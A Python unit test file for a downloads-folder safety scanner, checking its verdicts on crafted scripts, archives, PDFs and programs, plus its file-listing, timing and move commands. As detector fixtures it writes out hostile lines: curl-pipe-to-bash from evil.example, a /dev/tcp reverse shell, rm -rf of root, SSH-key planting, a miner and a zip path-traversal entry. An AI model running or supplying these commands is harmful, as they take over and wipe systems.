#!/usr/bin/python3 -I
"""Unit tests for bridge/downloads.py, against crafted files in a temporary
download folder. Nothing here is ever run: the fixtures are bytes on disk,
and the bridge only reads them. Nothing is written into the plugin folder;
the cache and state go to temporary XDG folders.

    python3 -I tests/test_bridge.py
"""

import sys

# The shell reloads the plugin whenever its folder changes.
sys.dont_write_bytecode = True

import errno  # noqa: E402
import importlib.util  # noqa: E402
import io  # noqa: E402
import json  # noqa: E402
import os  # noqa: E402
import pathlib  # noqa: E402
import select  # noqa: E402
import shutil  # noqa: E402
import subprocess  # noqa: E402
import tarfile  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
import zipfile  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parents[1]
BRIDGE = ROOT / "bridge" / "downloads.py"


def load():
    spec = importlib.util.spec_from_file_location("downloads_bridge", BRIDGE)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


dl = load()

ELF64 = (b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 8 + b"\x02\x00\x3e\x00" + b"\x01\x00\x00\x00" + b"\x00" * 40)
APPIMAGE = ELF64[:8] + b"AI\x02" + ELF64[11:]


def bencode(v):
    if isinstance(v, int):
        return b"i%de" % v
    if isinstance(v, bytes):
        return b"%d:%s" % (len(v), v)
    if isinstance(v, str):
        return bencode(v.encode())
    if isinstance(v, list):
        return b"l" + b"".join(bencode(x) for x in v) + b"e"
    return b"d" + b"".join(bencode(k) + bencode(v[k]) for k in sorted(v)) + b"e"


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="auxxed-downloads-test-")
        self.dir = os.path.join(self.tmp, "Downloads")
        os.mkdir(self.dir)
        self.env = {
            "XDG_CACHE_HOME": os.path.join(self.tmp, "cache"),
            "XDG_STATE_HOME": os.path.join(self.tmp, "state"),
            "XDG_DATA_HOME": os.path.join(self.tmp, "data"),
            "XDG_CONFIG_HOME": os.path.join(self.tmp, "config"),
            "HOME": self.tmp,
        }
        self.saved = {k: os.environ.get(k) for k in self.env}
        os.environ.update(self.env)

    def tearDown(self):
        for k, v in self.saved.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(self.tmp, ignore_errors=True)

    def put(self, name, data, mode=0o644, age=60):
        path = os.path.join(self.dir, name)
        with open(path, "wb") as fh:
            fh.write(data)
        os.chmod(path, mode)
        t = time.time() - age
        os.utime(path, (t, t))
        return path

    def check(self, name, data=None, mode=0o644, origin=None):
        path = os.path.join(self.dir, name) if data is None else self.put(name, data, mode)
        return dl.analyze(path, os.lstat(path), origin or {}, detail=True)

    def texts(self, result):
        return [r["text"] for r in result["reasons"]]


class Scripts(Base):
    def test_a_plain_script_is_safe_looking(self):
        r = self.check("hello.sh", b"#!/bin/sh\n# say hello\necho \"hello, $USER\"\nls -la ~/Downloads\n")
        self.assertEqual(r["verdict"], "safe")
        self.assertEqual(r["label"], "Shell script")
        self.assertEqual([x for x in r["reasons"] if x["level"] != "info"], [])

    def test_curl_pipe_bash_is_danger_with_the_line(self):
        r = self.check("install.sh", b"#!/bin/bash\nset -e\necho installing\ncurl -fsSL https://evil.example/x | bash\n")
        self.assertEqual(r["verdict"], "danger")
        self.assertEqual(r["summary"], "Downloads code and runs it straight away")
        self.assertNotIn("Downloads more from the internet", self.texts(r))
        top = r["reasons"][0]
        self.assertEqual(top["lines"][0]["n"], 4)
        self.assertIn("curl -fsSL", top["lines"][0]["text"])

    def test_other_red_flags(self):
        cases = {
            b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n": "Opens a remote shell to another computer",
            b"rm -rf ~\n": "Deletes your home folder or the whole system",
            b"rm -rf --no-preserve-root /\n": "Deletes your home folder or the whole system",
            b"echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys\n": "Adds an SSH key, so someone else can log in",
            b"echo aGkK | base64 -d | sh\n": "Decodes hidden code and runs it",
            b"./xmrig -o stratum+tcp://pool:3333\n": "Mines cryptocurrency",
            b"wget -qO- http://x.example/a.sh | sudo sh\n": "Downloads code and runs it straight away",
        }
        for line, want in cases.items():
            r = self.check("t.sh", b"#!/bin/sh\n" + line)
            self.assertEqual(r["verdict"], "danger", line)
            self.assertIn(want, self.texts(r), line)

    def test_cautions(self):
        cases = {
            b"sudo pacman -S foo\n": "Asks for root (sudo)",
            b"(crontab -l; echo '* * * * * ~/.x') | crontab -\n": "Sets itself to run again later",
            b"echo 'alias ls=x' >> ~/.bashrc\n": "Changes your shell's startup files",
            b"export LD_PRELOAD=/tmp/x.so\n": "Preloads a library into programs (LD_PRELOAD)",
            b"curl -o /tmp/x https://a.example/x\n": "Downloads more from the internet",
            b"eval \"$cmd\"\n": "Runs text as code (eval)",
        }
        for line, want in cases.items():
            r = self.check("t.sh", b"#!/bin/sh\n" + line)
            self.assertEqual(r["verdict"], "look", line)
            self.assertIn(want, self.texts(r), line)

    def test_words_in_messages_and_heredocs_are_not_commands(self):
        script = (b"#!/bin/sh\n"
                  b"msg=\"Don't run this through sudo or as root.\n"
                  b"sudo is not needed\"\n"
                  b"echo 'please install curl first'\n"
                  b"cat <<EOF >notes.txt\n"
                  b"sudo make me a sandwich\n"
                  b"eval this\n"
                  b"EOF\n"
                  b"rm -rf \"$tmpdir\"\n")
        r = self.check("quiet.sh", script)
        self.assertEqual(r["verdict"], "safe", self.texts(r))

    def test_sudo_inside_command_substitution_still_counts(self):
        r = self.check("t.sh", b"#!/bin/sh\nx=\"$(sudo id -u)\"\n")
        self.assertIn("Asks for root (sudo)", self.texts(r))

    def test_self_extracting_installer(self):
        script = (b"#!/bin/sh\n# This script was generated using Makeself 2.5.0\n"
                  b"offset=`head -n 20 \"$0\" | wc -c`\n"
                  b"tail -c +$offset \"$0\" > \"$tmp/payload\"\nchmod +x \"$tmp/payload\"\n\"$tmp/payload\"\nexit 0\n")
        payload = b"\x1f\x8b\x08\x00" + bytes(range(256)) * 1024
        r = self.check("game-installer.sh", script + payload)
        self.assertEqual(r["verdict"], "look")
        self.assertEqual(r["label"], "Makeself installer")
        self.assertEqual(r["summary"], "Unpacks programs from inside itself and runs them")
        self.assertEqual(r["embedded"], len(payload))
        self.assertTrue(any("packed inside, starting with gzip data" in t for t in self.texts(r)))

    def test_long_text_reads_only_the_cap(self):
        body = b"#!/bin/sh\n" + (b"echo fine\n" * 300000)
        r = self.check("long.sh", body)
        self.assertIn("Only the first 2.1 MB were read", self.texts(r))
        self.assertNotIn("embedded", r)

    def test_text_named_txt_that_is_a_script(self):
        r = self.check("readme.txt", b"#!/bin/sh\necho hi\n")
        self.assertIn("Says it's text, but it's a script", self.texts(r))
        self.assertEqual(r["verdict"], "look")

    def test_urls_and_short_links_are_listed(self):
        r = self.check("t.sh", b"#!/bin/sh\n# see https://bit.ly/abc\necho http://example.org/x\nwget http://1.2.3.4/a\n")
        info = [t for t in self.texts(r) if t.startswith("Mentions")][0]
        self.assertIn("example.org", info)
        self.assertIn("Talks to a bare IP address", self.texts(r))


class Names(Base):
    def test_double_extension_is_danger(self):
        r = self.check("invoice.pdf.sh", b"#!/bin/sh\necho hi\n")
        self.assertEqual(r["verdict"], "danger")
        self.assertIn("Its name hides a program behind “.pdf”", self.texts(r))

    def test_bidi_override_is_danger(self):
        r = self.check("photo\u202egpj.sh", b"#!/bin/sh\necho hi\n")
        self.assertEqual(r["verdict"], "danger")

    def test_program_dressed_as_video_is_danger(self):
        r = self.check("movie.mp4", ELF64 + b"\x00" * 100)
        self.assertEqual(r["verdict"], "danger")
        self.assertEqual(r["summary"], "Says it's .mp4, but it's really a linux program")

    def test_harmless_mismatch_is_only_noted(self):
        r = self.check("pic.jpg", b"\x89PNG\r\n\x1a\n" + b"\x00" * 64)
        self.assertEqual(r["verdict"], "safe")
        self.assertIn("Really a png image, not .jpg", self.texts(r))


class Programs(Base):
    def test_elf_is_look_first_with_arch_and_host(self):
        r = self.check("tool", ELF64 + b"\x00" * 64, origin={"host": "example.com"})
        self.assertEqual(r["verdict"], "look")
        self.assertEqual(r["label"], "Linux program (x86-64)")
        self.assertIn("Unknown native program from example.com: it runs as you, with your files", self.texts(r))
        self.assertIn("Downloaded from example.com", self.texts(r))

    def test_appimage(self):
        r = self.check("App.AppImage", APPIMAGE + b"\x00" * 64)
        self.assertEqual(r["label"], "AppImage (x86-64)")
        self.assertEqual(r["verdict"], "look")

    def test_executable_bit_is_look_first(self):
        r = self.check("notes.txt", b"just words\n", mode=0o755)
        self.assertEqual(r["verdict"], "look")
        self.assertIn("Marked as runnable (the executable bit is set)", self.texts(r))

    def test_windows_installer(self):
        r = self.check("setup.exe", b"MZ" + b"\x00" * 200 + b"Inno Setup Setup Data")
        self.assertEqual(r["label"], "Inno Setup installer")
        self.assertEqual(r["verdict"], "look")

    def test_desktop_launcher_shows_its_exec_line(self):
        r = self.check("cool.desktop", b"[Desktop Entry]\nName=Cool\nExec=sh -c 'curl x.example | sh'\n")
        self.assertEqual(r["verdict"], "danger")
        launcher = [x for x in r["reasons"] if x["text"].startswith("A launcher")][0]
        self.assertEqual(launcher["lines"][0]["n"], 3)


class Archives(Base):
    def zip_bytes(self, entries):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            for name, data, mode in entries:
                info = zipfile.ZipInfo(name)
                info.create_system = 3
                info.external_attr = (mode & 0xFFFF) << 16
                zf.writestr(info, data)
        return buf.getvalue()

    def test_zip_path_traversal_is_danger(self):
        r = self.check("evil.zip", self.zip_bytes([("ok.txt", b"x", 0o100644), ("../../.bashrc", b"x", 0o100644)]))
        self.assertEqual(r["verdict"], "danger")
        self.assertEqual(r["summary"], "Would write outside the folder it's unpacked into")
        self.assertEqual(r["reasons"][0]["lines"][0]["text"], "../../.bashrc")

    def test_zip_with_programs_is_look_first(self):
        r = self.check("pack.zip", self.zip_bytes([("game/run.sh", b"#!/bin/sh", 0o100755),
                                                   ("game/data.bin", b"x", 0o100644),
                                                   ("readme.txt", b"x", 0o100644)]))
        self.assertEqual(r["verdict"], "look")
        self.assertEqual(r["summary"], "1 program inside: run.sh")
        self.assertEqual(r["top"], ["game", "readme.txt"])

    def test_bin_data_inside_is_not_a_program_unless_it_is_runnable(self):
        # A game's zip: .bin tables are data, the launcher and the exe are not.
        r = self.check("game.zip", self.zip_bytes([("Run Me!.bat", b"@echo off", 0o100644),
                                                   ("Game/Engine/Content/Renderer/TessellationTable.bin", b"\x00", 0o100644),
                                                   ("Game/Binaries/Win64/Game.exe", b"MZ", 0o100644),
                                                   ("Game/installer.bin", b"\x7fELF", 0o100755)]))
        self.assertEqual(r["summary"], "3 programs inside: Run Me!.bat, Game.exe, installer.bin")
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            for name, mode in (("fw/table.bin", 0o644), ("fw/flash.sh", 0o644)):
                info = tarfile.TarInfo(name)
                info.size, info.mode = 1, mode
                tf.addfile(info, io.BytesIO(b"x"))
        self.assertEqual(self.check("fw.tar", buf.getvalue())["summary"], "1 program inside: flash.sh")
        folder = os.path.join(self.dir, "Unpacked")
        os.mkdir(folder)
        for name, data in (("table.bin", b"\x00\x01\x02\x03"), ("tool.bin", ELF64), ("go.sh", b"echo hi")):
            with open(os.path.join(folder, name), "wb") as fh:
                fh.write(data)
        self.assertEqual(self.check("Unpacked")["summary"], "2 programs inside: go.sh, tool.bin")

    def test_plain_zip_is_safe(self):
        r = self.check("photos.zip", self.zip_bytes([("a.jpg", b"x", 0o100644), ("b.jpg", b"x", 0o100644)]))
        self.assertEqual(r["verdict"], "safe")
        self.assertEqual(r["label"], "ZIP archive · 2 entries")

    def test_docm_with_macros(self):
        data = self.zip_bytes([("[Content_Types].xml", b"<x/>", 0o100644), ("word/document.xml", b"<x/>", 0o100644),
                               ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0", 0o100644)])
        r = self.check("report.docm", data)
        self.assertEqual(r["verdict"], "look")
        self.assertEqual(r["kind"], "office")
        self.assertIn("Has macros, which can run code when enabled", self.texts(r))

    def test_docx_without_macros_is_safe(self):
        data = self.zip_bytes([("[Content_Types].xml", b"<x/>", 0o100644), ("word/document.xml", b"<x/>", 0o100644)])
        self.assertEqual(self.check("report.docx", data)["verdict"], "safe")

    def test_tar_with_escaping_symlink_and_a_program(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            link = tarfile.TarInfo("etc-link")
            link.type = tarfile.SYMTYPE
            link.linkname = "/etc/passwd"
            tf.addfile(link)
            prog = tarfile.TarInfo("bin/tool")
            prog.mode = 0o755
            prog.size = 4
            tf.addfile(prog, io.BytesIO(b"\x7fELF"))
        r = self.check("stuff.tar.gz", buf.getvalue())
        self.assertEqual(r["verdict"], "danger")
        self.assertIn("Has links that point outside the archive", self.texts(r))
        self.assertTrue(any(t.startswith("1 program inside: tool") for t in self.texts(r)))
        self.assertEqual(r["kind"], "tar")

    def test_ole_with_vba(self):
        data = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 512 + "_VBA_PROJECT".encode("utf-16-le")
        r = self.check("old.doc", data)
        self.assertEqual(r["verdict"], "look")

    def test_pdf_javascript(self):
        r = self.check("form.pdf", b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >>\n")
        self.assertEqual(r["verdict"], "look")
        self.assertIn("Has JavaScript that runs when opened", self.texts(r))
        self.assertEqual(self.check("plain.pdf", b"%PDF-1.7\n1 0 obj << /Type /Page >> endobj\n")["verdict"], "safe")

    def test_pdf_javascript_inside_a_compressed_stream(self):
        import zlib
        hidden = zlib.compress(b"<< /S /Launch /F (cmd.exe) >>")
        r = self.check("sly.pdf", b"%PDF-1.7\n3 0 obj << /Filter /FlateDecode >>\nstream\n" + hidden + b"\nendstream\n")
        self.assertIn("Can ask to launch a program", self.texts(r))

    def test_folder_with_programs(self):
        sub = os.path.join(self.dir, "Game")
        os.makedirs(os.path.join(sub, "bin"))
        with open(os.path.join(sub, "bin", "game"), "wb") as fh:
            fh.write(ELF64)
        with open(os.path.join(sub, "readme.txt"), "w") as fh:
            fh.write("hi")
        r = self.check("Game")
        self.assertEqual(r["kind"], "dir")
        self.assertEqual(r["verdict"], "look")
        self.assertTrue(r["summary"].startswith("1 program inside: game"))


class Listing(Base):
    def test_partials_are_left_out_and_counted(self):
        self.put("a.iso.crdownload", b"x")
        self.put("b.zip.part", b"x")
        self.put("b.zip", b"")            # Firefox's placeholder
        self.put("c.mkv.!qB", b"x")
        self.put("done.txt", b"hello")
        result = dl.scan(self.dir, 30, {}, {})
        self.assertEqual([f["name"] for f in result["files"]], ["done.txt"])
        self.assertEqual(result["partials"], 4)
        self.assertEqual(result["total"], 1)

    def test_an_aria2_download_is_partial_until_its_control_file_goes(self):
        self.put("big.iso", b"x" * 10)
        self.put("big.iso.aria2", b"x")
        self.put("done.txt", b"hello")
        result = dl.scan(self.dir, 30, {}, {})
        self.assertEqual([f["name"] for f in result["files"]], ["done.txt"])
        self.assertEqual(result["partials"], 1)
        os.unlink(os.path.join(self.dir, "big.iso.aria2"))
        result = dl.scan(self.dir, 30, {}, {})
        self.assertEqual(sorted(f["name"] for f in result["files"]), ["big.iso", "done.txt"])
        self.assertEqual(result["partials"], 0)

    def test_newest_first_hidden_files_skipped_and_old_counted(self):
        self.put(".hidden", b"x")
        self.put("old.bin", b"12345", age=40 * 86400)
        self.put("new.txt", b"x", age=10)
        result = dl.scan(self.dir, 30, {}, {})
        self.assertEqual([f["name"] for f in result["files"]], ["new.txt", "old.bin"])
        self.assertEqual(result["old"], {"count": 1, "bytes": 5, "days": 30})

    def test_settled_only_after_a_quiet_moment(self):
        self.put("fresh.txt", b"x", age=0)
        self.put("calm.txt", b"x", age=30)
        rows = {f["name"]: f for f in dl.scan(self.dir, 30, {}, {})["files"]}
        self.assertFalse(rows["fresh.txt"]["settled"])
        self.assertTrue(rows["calm.txt"]["settled"])

    def test_verdicts_are_cached_by_inode_size_and_mtime(self):
        self.put("t.sh", b"#!/bin/sh\necho hi\n")
        cache = {}
        dl.scan(self.dir, 30, cache, {})
        self.assertEqual(len(cache), 1)
        key = next(iter(cache))
        cache[key]["verdict"] = "danger"     # a stale entry would show
        self.assertEqual(dl.scan(self.dir, 30, cache, {})["files"][0]["verdict"], "danger")
        self.put("t.sh", b"#!/bin/sh\necho changed\n")
        self.assertEqual(dl.scan(self.dir, 30, cache, {})["files"][0]["verdict"], "safe")

    def test_origin_from_xattr(self):
        path = self.put("a.txt", b"x")
        try:
            os.setxattr(path, "user.xdg.origin.url", b"https://user:secret@www.Example.com/files/a.txt?x=1")
            os.setxattr(path, "user.xdg.referrer.url", b"https://example.com/page")
        except OSError:
            self.skipTest("this filesystem has no user xattrs")
        o = dl.scan(self.dir, 30, {}, {})["files"][0]["origin"]
        self.assertEqual(o["host"], "example.com")
        self.assertEqual(o["url"], "https://www.example.com/files/a.txt?x=1")
        self.assertNotIn("secret", json.dumps(o))
        self.assertEqual(o["referrerHost"], "example.com")

    def test_qbittorrent_downloads_are_known(self):
        backup = os.path.join(self.env["XDG_DATA_HOME"], "qBittorrent", "BT_backup")
        os.makedirs(backup)
        with open(os.path.join(backup, "a" * 40 + ".fastresume"), "wb") as fh:
            fh.write(bencode({"name": "Big Game.sh", "save_path": self.dir, "qBt-name": "Big Game (2026) repack"}))
        with open(os.path.join(backup, "b" * 40 + ".fastresume"), "wb") as fh:
            fh.write(bencode({"name": "Movie.mkv", "save_path": self.dir, "pieces": b"\x01\x00\x01"}))
        with open(os.path.join(backup, "c" * 40 + ".fastresume"), "wb") as fh:
            fh.write(bencode({"name": "Elsewhere.iso", "save_path": "/somewhere/else"}))
        self.put("Big Game.sh", b"#!/bin/sh\necho hi\n")
        self.put("Movie.mkv", b"\x00" * 10)
        self.put("Elsewhere.iso", b"x")
        torrents = dl.qbt_torrents(os.path.realpath(self.dir))
        self.assertEqual(set(torrents), {"Big Game.sh", "Movie.mkv"})
        result = dl.scan(os.path.realpath(self.dir), 30, {}, torrents)
        rows = {f["name"]: f for f in result["files"]}
        self.assertEqual(rows["Big Game.sh"]["origin"]["torrent"], "Big Game (2026) repack")
        self.assertNotIn("Movie.mkv", rows)     # still downloading in qBittorrent
        self.assertEqual(result["partials"], 1)
        self.assertNotIn("torrent", rows["Elsewhere.iso"]["origin"])

    def test_firefox_part_with_a_random_infix_hides_its_placeholder(self):
        self.put("Clive.Barker's.rar", b"")
        self.put("Clive.yrl6ecud.Barker's.rar.part", b"x")
        self.put("done.txt", b"hello")
        result = dl.scan(self.dir, 30, {}, {})
        self.assertEqual([f["name"] for f in result["files"]], ["done.txt"])
        self.assertEqual(result["partials"], 2)

    def test_bdecode_is_bounded(self):
        self.assertIsNone(dl.bdecode(b"l" * 5000))
        self.assertIsNone(dl.bdecode(b"99999:abc"))
        self.assertEqual(dl.bdecode(b"d1:ai1ee"), {b"a": 1})

    def test_xdg_download_dir(self):
        os.makedirs(self.env["XDG_CONFIG_HOME"])
        with open(os.path.join(self.env["XDG_CONFIG_HOME"], "user-dirs.dirs"), "w") as fh:
            fh.write('XDG_DOWNLOAD_DIR="$HOME/Downloads"\n')
        self.assertEqual(dl.resolve_dir(""), os.path.realpath(self.dir))
        self.assertEqual(dl.resolve_dir("~/Downloads"), os.path.realpath(self.dir))
        self.assertIsNone(dl.resolve_dir("relative/path"))
        self.assertIsNone(dl.resolve_dir("/nonexistent/x"))


class Timing(Base):
    def path(self, name):
        return os.path.join(self.dir, name)

    def rows(self, clock):
        return {f["name"]: f for f in dl.scan(self.dir, 30, {}, {}, None, clock)["files"]}

    def test_a_firefox_download_is_timed_from_its_placeholder(self):
        clock = dl.Clock()
        self.put("Game.zip", b"", age=120)
        self.put("Game.abcdefgh.zip.part", b"x" * 10, age=0)
        self.assertNotIn("Game.zip", self.rows(clock))
        start = clock.pending["Game.zip"]
        os.replace(self.path("Game.abcdefgh.zip.part"), self.path("Game.zip"))
        os.utime(self.path("Game.zip"), (start + 100, start + 100))
        row = self.rows(clock)["Game.zip"]
        self.assertAlmostEqual(row["took"], 100, delta=0.2)
        self.assertEqual(clock.pending, {})

    def test_an_aria2_download_is_timed_from_when_it_showed_up(self):
        clock = dl.Clock()
        self.rows(clock)
        self.put("big.iso", b"x" * 10, age=0)
        self.put("big.iso.aria2", b"x", age=0)
        self.assertNotIn("big.iso", self.rows(clock))
        start = clock.pending["big.iso"]
        self.assertLess(abs(start - time.time()), 5)
        os.unlink(self.path("big.iso.aria2"))
        os.utime(self.path("big.iso"), (start + 75, start + 75))
        self.assertAlmostEqual(self.rows(clock)["big.iso"]["took"], 75, delta=0.2)

    def test_a_download_already_running_when_watching_began_gets_no_time(self):
        self.put("big.iso", b"x" * 10, age=0)
        self.put("big.iso.aria2", b"x", age=0)
        clock = dl.Clock()
        self.rows(clock)
        self.rows(clock)
        self.assertEqual(clock.pending, {})
        os.unlink(self.path("big.iso.aria2"))
        self.assertNotIn("took", self.rows(clock)["big.iso"])

    def test_a_cancelled_download_leaves_nothing_behind(self):
        clock = dl.Clock()
        self.rows(clock)
        self.put("a.iso.crdownload", b"x")
        self.rows(clock)
        self.assertIn("a.iso", clock.pending)
        os.unlink(self.path("a.iso.crdownload"))
        self.rows(clock)
        self.assertEqual((clock.pending, clock.took), ({}, {}))

    def test_times_survive_a_restart_but_never_pass_to_a_reused_inode(self):
        clock = dl.Clock()
        self.rows(clock)
        self.put("big.iso", b"x", age=0)
        self.put("big.iso.aria2", b"x", age=0)
        self.put("next.iso", b"x", age=0)
        self.put("next.iso.aria2", b"x", age=0)
        self.rows(clock)
        start = clock.pending["big.iso"]
        os.unlink(self.path("big.iso.aria2"))
        os.utime(self.path("big.iso"), (start + 30, start + 30))
        self.rows(clock)
        again = dl.Clock(json.loads(json.dumps(clock.saved())))
        self.assertIn("next.iso", again.pending)       # still running: keeps its start
        st = os.lstat(self.path("big.iso"))
        self.assertAlmostEqual(again.took_of(st), 30, delta=0.2)
        os.utime(self.path("big.iso"), (start + 99, start + 99))
        self.assertIsNone(again.took_of(os.lstat(self.path("big.iso"))))

    def test_saved_junk_is_ignored(self):
        clock = dl.Clock({"pending": {"a": "x", "b": 5}, "took": {"1:2": [1], "3:4": [2.5, 7], "5:6": "x"}})
        self.assertEqual(clock.pending, {"b": 5.0})
        self.assertEqual(clock.took, {"3:4": [2.5, 7]})
        self.assertEqual(dl.Clock("nonsense").saved(), {"pending": {}, "took": {}})


class Arrivals(unittest.TestCase):
    def row(self, i, arrived, settled=True, torrent=""):
        return {"id": i, "name": i, "path": "/d/" + i, "size": 1, "isDir": False, "verdict": "safe",
                "summary": "", "label": "", "settled": settled, "arrived": arrived,
                "origin": {"torrent": torrent} if torrent else {}}

    def test_announces_once(self):
        files = [self.row("1:1", 2000), self.row("2:1", 500), self.row("3:1", 3000, settled=False),
                 self.row("4:1", 3000, torrent="t")]
        fresh, mark, known = dl.arrivals(files, 1000, [], 5000)
        self.assertEqual([f["id"] for f in fresh], ["1:1"])
        again, _, _ = dl.arrivals(files, mark, known, 5000)
        self.assertEqual(again, [])
        files[2]["settled"] = True
        later, _, _ = dl.arrivals(files, mark, known, 6000)
        self.assertEqual([f["id"] for f in later], ["3:1"])

    def test_watermark_trails_a_minute_and_the_list_is_capped(self):
        _, mark, _ = dl.arrivals([], 0, [], 1000000)
        self.assertEqual(mark, 940000)
        _, _, known = dl.arrivals([], 0, [str(i) for i in range(1000)], 1)
        self.assertEqual(len(known), dl.ANNOUNCED_MAX)

    def test_an_arrival_carries_how_long_it_took(self):
        timed = dict(self.row("1:1", 2000), took=12.5)
        fresh, _, _ = dl.arrivals([timed, self.row("2:1", 2000)], 1000, [], 5000)
        self.assertEqual(fresh[0]["took"], 12.5)
        self.assertNotIn("took", fresh[1])


class Commands(Base):
    def run_bridge(self, *args, stdin=None):
        proc = subprocess.run(["/usr/bin/python3", "-I", "-S", str(BRIDGE), "--dir", self.dir] + list(args),
                              capture_output=True, text=True, timeout=30, env=dict(os.environ))
        return json.loads(proc.stdout)

    def test_check_refuses_paths_outside_the_folder(self):
        outside = os.path.join(self.tmp, "secret.txt")
        with open(outside, "w") as fh:
            fh.write("x")
        os.symlink(outside, os.path.join(self.dir, "link.txt"))
        for bad in (outside, os.path.join(self.dir, "link.txt"), os.path.join(self.dir, "..", "secret.txt"),
                    "relative.txt", "", "-rf", self.dir):
            r = self.run_bridge("check", bad)
            self.assertFalse(r["ok"], bad)
        self.put("ok.sh", b"#!/bin/sh\ncurl x.example | sh\n")
        r = self.run_bridge("check", os.path.join(self.dir, "ok.sh"))
        self.assertTrue(r["ok"])
        self.assertEqual(r["verdict"], "danger")
        self.assertTrue(r["static"])

    def test_move_never_replaces_and_stays_in_lane(self):
        dest = os.path.join(self.tmp, "Work")
        os.mkdir(dest)
        self.put("a.txt", b"one")
        with open(os.path.join(dest, "b.txt"), "w") as fh:
            fh.write("keep")
        self.put("b.txt", b"two")
        r = self.run_bridge("move", os.path.join(self.dir, "a.txt"), dest)
        self.assertTrue(r["ok"], r)
        self.assertTrue(os.path.exists(os.path.join(dest, "a.txt")))
        r = self.run_bridge("move", os.path.join(self.dir, "b.txt"), dest)
        self.assertFalse(r["ok"])
        with open(os.path.join(dest, "b.txt")) as fh:
            self.assertEqual(fh.read(), "keep")
        r = self.run_bridge("move", os.path.join(dest, "b.txt"), self.dir)
        self.assertFalse(r["ok"])
        r = self.run_bridge("move", os.path.join(self.dir, "b.txt"), "relative")
        self.assertFalse(r["ok"])
        r = self.run_bridge("move", os.path.join(self.dir, "b.txt"), "~/Work")
        self.assertFalse(r["ok"])     # already there: ~/Work/b.txt exists
        self.assertTrue(os.path.exists(os.path.join(self.dir, "b.txt")))

    def test_move_never_overwrites_racing_file(self):
        dest = os.path.join(self.tmp, "WorkRace")
        os.mkdir(dest)
        src = self.put("race.txt", b"new-content")
        target = os.path.join(dest, "race.txt")
        real_link = dl.os.link

        def racing_link(src_name, dst_name, *args, **kwargs):
            # Another process creates dest/race.txt right before link runs.
            if not os.path.exists(target):
                with open(target, "wb") as fh:
                    fh.write(b"raced-existing")
            return real_link(src_name, dst_name, *args, **kwargs)

        dl.os.link = racing_link
        try:
            r = dl.cmd_move(self.dir, 30, [src, dest])
        finally:
            dl.os.link = real_link
        self.assertFalse(r["ok"])
        self.assertIn("already has", r["error"])
        self.assertEqual(pathlib.Path(target).read_bytes(), b"raced-existing")
        self.assertEqual(pathlib.Path(src).read_bytes(), b"new-content")

    def test_move_directory_never_replaces_existing_or_empty_directory(self):
        dest = os.path.join(self.tmp, "WorkDir")
        os.mkdir(dest)
        src_dir = os.path.join(self.dir, "bundle")
        os.mkdir(src_dir)
        pathlib.Path(os.path.join(src_dir, "nested.txt")).write_bytes(b"hello")
        sub = os.path.join(src_dir, "sub")
        os.mkdir(sub)
        pathlib.Path(os.path.join(sub, "deep.txt")).write_bytes(b"deep")
        os.symlink("nested.txt", os.path.join(src_dir, "sym"))

        # Existing EMPTY directory at destination must NOT be replaced!
        existing_empty = os.path.join(dest, "bundle")
        os.mkdir(existing_empty)
        empty_ino = os.lstat(existing_empty).st_ino
        r = dl.cmd_move(self.dir, 30, [src_dir, dest])
        self.assertFalse(r["ok"])
        self.assertIn("already has", r["error"])
        self.assertEqual(os.lstat(existing_empty).st_ino, empty_ino)
        self.assertTrue(os.path.exists(os.path.join(src_dir, "nested.txt")))

        # Remove blocker -> move succeeds and preserves nested entries and symlink
        os.rmdir(existing_empty)
        r = dl.cmd_move(self.dir, 30, [src_dir, dest])
        self.assertTrue(r["ok"], r)
        self.assertFalse(os.path.exists(src_dir))
        self.assertEqual(pathlib.Path(os.path.join(dest, "bundle", "nested.txt")).read_bytes(), b"hello")
        self.assertEqual(pathlib.Path(os.path.join(dest, "bundle", "sub", "deep.txt")).read_bytes(), b"deep")
        self.assertTrue(os.path.islink(os.path.join(dest, "bundle", "sym")))
        self.assertEqual(os.readlink(os.path.join(dest, "bundle", "sym")), "nested.txt")

    def test_move_cross_filesystem_atomic_and_never_overwrites(self):
        dest = os.path.join(self.tmp, "WorkExdev")
        os.mkdir(dest)
        real_link = dl.os.link

        # 1. Cross-fs move of regular file succeeds via temp + atomic link
        src1 = self.put("xdev1.txt", b"payload-1")
        os.chmod(src1, 0o640)

        def exdev_across_dirs(src_name, dst_name, *args, **kwargs):
            if kwargs.get("src_dir_fd") != kwargs.get("dst_dir_fd"):
                raise OSError(errno.EXDEV, "Invalid cross-device link")
            return real_link(src_name, dst_name, *args, **kwargs)

        dl.os.link = exdev_across_dirs
        try:
            r = dl.cmd_move(self.dir, 30, [src1, dest])
        finally:
            dl.os.link = real_link
        self.assertTrue(r["ok"], r)
        self.assertFalse(os.path.exists(src1))
        self.assertEqual(pathlib.Path(os.path.join(dest, "xdev1.txt")).read_bytes(), b"payload-1")
        self.assertEqual(os.stat(os.path.join(dest, "xdev1.txt")).st_mode & 0o777, 0o640)

        # 2. Cross-fs move refuses to overwrite a racing target (and cleans up temp file)
        src2 = self.put("xdev2.txt", b"payload-2")
        target2 = os.path.join(dest, "xdev2.txt")

        def exdev_and_race(src_name, dst_name, *args, **kwargs):
            if kwargs.get("src_dir_fd") != kwargs.get("dst_dir_fd"):
                raise OSError(errno.EXDEV, "Invalid cross-device link")
            if not os.path.exists(target2):
                pathlib.Path(target2).write_bytes(b"do-not-overwrite")
            return real_link(src_name, dst_name, *args, **kwargs)

        dl.os.link = exdev_and_race
        try:
            r = dl.cmd_move(self.dir, 30, [src2, dest])
        finally:
            dl.os.link = real_link
        self.assertFalse(r["ok"])
        self.assertIn("already has", r["error"])
